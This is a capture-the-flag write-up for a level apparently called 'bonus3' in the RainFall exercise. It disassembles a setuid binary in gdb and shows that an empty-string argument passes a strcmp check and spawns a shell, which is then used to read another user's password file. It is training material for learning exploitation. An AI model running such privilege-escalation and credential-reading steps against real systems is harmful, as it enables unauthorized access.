# Bonus 3


<br>

### >> [Flag file](./flag) <<

<br>

### >> [Source file](./source.c) <<

<br>


## TL;DR:

```bash
echo cat /home/user/end/.pass | ./bonus3 ""
```

<br>


## Explanation:


#### Step 1:

- What's in the home directory:
```bash
ls -la
```

> ```
> dr-xr-x---+ 1 bonus3 bonus3   80 Mar  6  2016 .
> dr-x--x--x  1 root   root    340 Sep 23  2015 ..
> -rw-r--r--  1 bonus3 bonus3  220 Apr  3  2012 .bash_logout
> -rw-r--r--  1 bonus3 bonus3 3530 Sep 23  2015 .bashrc
> -rwsr-s---+ 1 end    users  5595 Mar  6  2016 bonus3
> -rw-r--r--+ 1 bonus3 bonus3   65 Sep 23  2015 .pass
> -rw-r--r--  1 bonus3 bonus3  675 Apr  3  2012 .profile
> ```


#### Step 2:

- Let's see what functions are in the `bonus3` binary:
```bash
gdb -q ./bonus3
info function
```

> ```asm
> 0x0804836c  _init
> 0x080483b0  strcmp
> 0x080483b0  strcmp@plt
> 0x080483c0  fclose
> 0x080483c0  fclose@plt
> 0x080483d0  fread
> 0x080483d0  fread@plt
> 0x080483e0  puts
> 0x080483e0  puts@plt
> 0x080483f0  __gmon_start__
> 0x080483f0  __gmon_start__@plt
> 0x08048400  __libc_start_main
> 0x08048400  __libc_start_main@plt
> 0x08048410  fopen
> 0x08048410  fopen@plt
> 0x08048420  execl
> 0x08048420  execl@plt
> 0x08048430  atoi
> 0x08048430  atoi@plt
> 0x08048440  _start
> 0x08048470  __do_global_dtors_aux
> 0x080484d0  frame_dummy
> 0x080484f4  main
> 0x08048620  __libc_csu_init
> 0x08048690  __libc_csu_fini
> 0x08048692  __i686.get_pc_thunk.bx
> 0x080486a0  __do_global_ctors_aux
> 0x080486cc  _fini
> ```
> Only `main` seems interesting.

#### Step 3:


- Let's disassemble `main` then:

```bash
set pagination off
disas main
```

> ```asm
> Dump of assembler code for function main:
>     0x080484f4 <+0>:     push   %ebp
>     0x080484f5 <+1>:     mov    %esp,%ebp
>     0x080484f7 <+3>:     push   %edi
>     0x080484f8 <+4>:     push   %ebx
>     0x080484f9 <+5>:     and    $0xfffffff0,%esp          ; align stack to 16 bytes
>     0x080484fc <+8>:     sub    $0xa0,%esp                ; allocate 160 bytes on stack
>     0x08048502 <+14>:    mov    $0x80486f0,%edx           ; %edx = "r" (0x80486f0)
>     0x08048507 <+19>:    mov    $0x80486f2,%eax           ; %eax = "/home/user/end/.pass" (0x80486f2)
>     0x0804850c <+24>:    mov    %edx,0x4(%esp)            ; arg2 = "r"
>     0x08048510 <+28>:    mov    %eax,(%esp)               ; arg1 = "/home/user/end/.pass"
>     0x08048513 <+31>:    call   0x8048410 <fopen@plt>     ; fp = fopen("/home/user/end/.pass", "r")
>     0x08048518 <+36>:    mov    %eax,0x9c(%esp)           ; [esp+0x9c] = fp
>     0x0804851f <+43>:    lea    0x18(%esp),%ebx           ; %ebx = &buf[0] (at esp + 0x18)
>     0x08048523 <+47>:    mov    $0x0,%eax                 ; fill value = 0
>     0x08048528 <+52>:    mov    $0x21,%edx                ; count = 0x21 (33 dwords = 132 bytes: [esp+0x18 .. esp+0x9b])
>     0x0804852d <+57>:    mov    %ebx,%edi
>     0x0804852f <+59>:    mov    %edx,%ecx
>     0x08048531 <+61>:    rep stos %eax,%es:(%edi)         ; zero 132 bytes starting at esp + 0x18
>     0x08048533 <+63>:    cmpl   $0x0,0x9c(%esp)           ; fp == NULL ?
>     0x0804853b <+71>:    je     0x8048543 <main+79>       ; if fp == NULL, return -1 (0xffffffff)
>     0x0804853d <+73>:    cmpl   $0x2,0x8(%ebp)            ; argc == 2 ?
>     0x08048541 <+77>:    je     0x804854d <main+89>       ; if argc == 2, continue
>     0x08048543 <+79>:    mov    $0xffffffff,%eax          ; return value = -1
>     0x08048548 <+84>:    jmp    0x8048615 <main+289>      ; return -1
>     0x0804854d <+89>:    lea    0x18(%esp),%eax           ; %eax = &buf[0] (at esp + 0x18)
>     0x08048551 <+93>:    mov    0x9c(%esp),%edx           ; %edx = fp
>     0x08048558 <+100>:   mov    %edx,0xc(%esp)            ; arg4 = fp
>     0x0804855c <+104>:   movl   $0x42,0x8(%esp)           ; arg3 = 0x42 (66 bytes)
>     0x08048564 <+112>:   movl   $0x1,0x4(%esp)            ; arg2 = 1
>     0x0804856c <+120>:   mov    %eax,(%esp)               ; arg1 = buf (esp + 0x18 .. esp + 0x59)
>     0x0804856f <+123>:   call   0x80483d0 <fread@plt>     ; fread(buf, 1, 0x42, fp)
>     0x08048574 <+128>:   movb   $0x0,0x59(%esp)           ; buf[0x41] = '\0' (esp + 0x18 + 0x41 = esp + 0x59)
>     0x08048579 <+133>:   mov    0xc(%ebp),%eax            ; %eax = argv
>     0x0804857c <+136>:   add    $0x4,%eax                 ; %eax = &argv[1]
>     0x0804857f <+139>:   mov    (%eax),%eax               ; %eax = argv[1]
>     0x08048581 <+141>:   mov    %eax,(%esp)               ; arg1 = argv[1]
>     0x08048584 <+144>:   call   0x8048430 <atoi@plt>      ; %eax = atoi(argv[1]) (unbounded index!)
>     0x08048589 <+149>:   movb   $0x0,0x18(%esp,%eax,1)    ; buf[atoi(argv[1])] = '\0' (arbitrary write of 0 relative to buf)
>     0x0804858e <+154>:   lea    0x18(%esp),%eax           ; %eax = &buf[0]
>     0x08048592 <+158>:   lea    0x42(%eax),%edx           ; %edx = buf + 0x42 (esp + 0x5a)
>     0x08048595 <+161>:   mov    0x9c(%esp),%eax           ; %eax = fp
>     0x0804859c <+168>:   mov    %eax,0xc(%esp)            ; arg4 = fp
>     0x080485a0 <+172>:   movl   $0x41,0x8(%esp)           ; arg3 = 0x41 (65 bytes)
>     0x080485a8 <+180>:   movl   $0x1,0x4(%esp)            ; arg2 = 1
>     0x080485b0 <+188>:   mov    %edx,(%esp)               ; arg1 = buf + 0x42 (esp + 0x5a .. esp + 0x9a)
>     0x080485b3 <+191>:   call   0x80483d0 <fread@plt>     ; fread(buf + 0x42, 1, 0x41, fp)
>     0x080485b8 <+196>:   mov    0x9c(%esp),%eax           ; %eax = fp
>     0x080485bf <+203>:   mov    %eax,(%esp)               ; arg1 = fp
>     0x080485c2 <+206>:   call   0x80483c0 <fclose@plt>    ; fclose(fp)
>     0x080485c7 <+211>:   mov    0xc(%ebp),%eax            ; %eax = argv
>     0x080485ca <+214>:   add    $0x4,%eax                 ; %eax = &argv[1]
>     0x080485cd <+217>:   mov    (%eax),%eax               ; %eax = argv[1]
>     0x080485cf <+219>:   mov    %eax,0x4(%esp)            ; arg2 = argv[1]
>     0x080485d3 <+223>:   lea    0x18(%esp),%eax           ; %eax = &buf[0]
>     0x080485d7 <+227>:   mov    %eax,(%esp)               ; arg1 = buf
>     0x080485da <+230>:   call   0x80483b0 <strcmp@plt>    ; strcmp(buf, argv[1])
>     0x080485df <+235>:   test   %eax,%eax                 ; equal ?
>     0x080485e1 <+237>:   jne    0x8048601 <main+269>      ; if != 0, print second read buffer
>     0x080485e3 <+239>:   movl   $0x0,0x8(%esp)            ; arg3 = (char *)NULL
>     0x080485eb <+247>:   movl   $0x8048707,0x4(%esp)      ; arg2 = "sh" (0x8048707)
>     0x080485f3 <+255>:   movl   $0x804870a,(%esp)         ; arg1 = "/bin/sh" (0x804870a)
>     0x080485fa <+262>:   call   0x8048420 <execl@plt>     ; execl("/bin/sh", "sh", NULL)
>     0x080485ff <+267>:   jmp    0x8048610 <main+284>      ; return 0
>     0x08048601 <+269>:   lea    0x18(%esp),%eax           ; %eax = &buf[0]
>     0x08048605 <+273>:   add    $0x42,%eax                ; %eax = buf + 0x42
>     0x08048608 <+276>:   mov    %eax,(%esp)               ; arg1 = buf + 0x42
>     0x0804860b <+279>:   call   0x80483e0 <puts@plt>      ; puts(buf + 0x42)
>     0x08048610 <+284>:   mov    $0x0,%eax                 ; return value = 0
>     0x08048615 <+289>:   lea    -0x8(%ebp),%esp
>     0x08048618 <+292>:   pop    %ebx
>     0x08048619 <+293>:   pop    %edi
>     0x0804861a <+294>:   pop    %ebp
>     0x0804861b <+295>:   ret    
> End of assembler dump.
> ```
> There is a lot of code but only 2 things are important:
> 1. There is a `char buf[66]` where we do `buf[atoi(argv[1])] = 0` ;
> 2. After that, we do `strcmp(buf, argv[1])` and if they are equal, we execute `execl("/bin/sh", "sh", NULL)`.
>
> So the solution is simple, let's make `atoi(argv[1])` equal to `0`.


#### Step 4:

- Try to run the program such as `atoi(argv[1])` is equal to `0`:
```bash
./bonus3 ""
```


#### Step 5:

- Get the last flag!
```bash
cat /home/user/end/.pass
```

<br>

<hr>

<br>

```
end@RainFall:~$ cat end 
Congratulations graduate!
```

<br>

<br>

[[<<]](/bonus2/walkthrough.md) &nbsp; [[Back to main page]](/Readme.md) &nbsp; >>
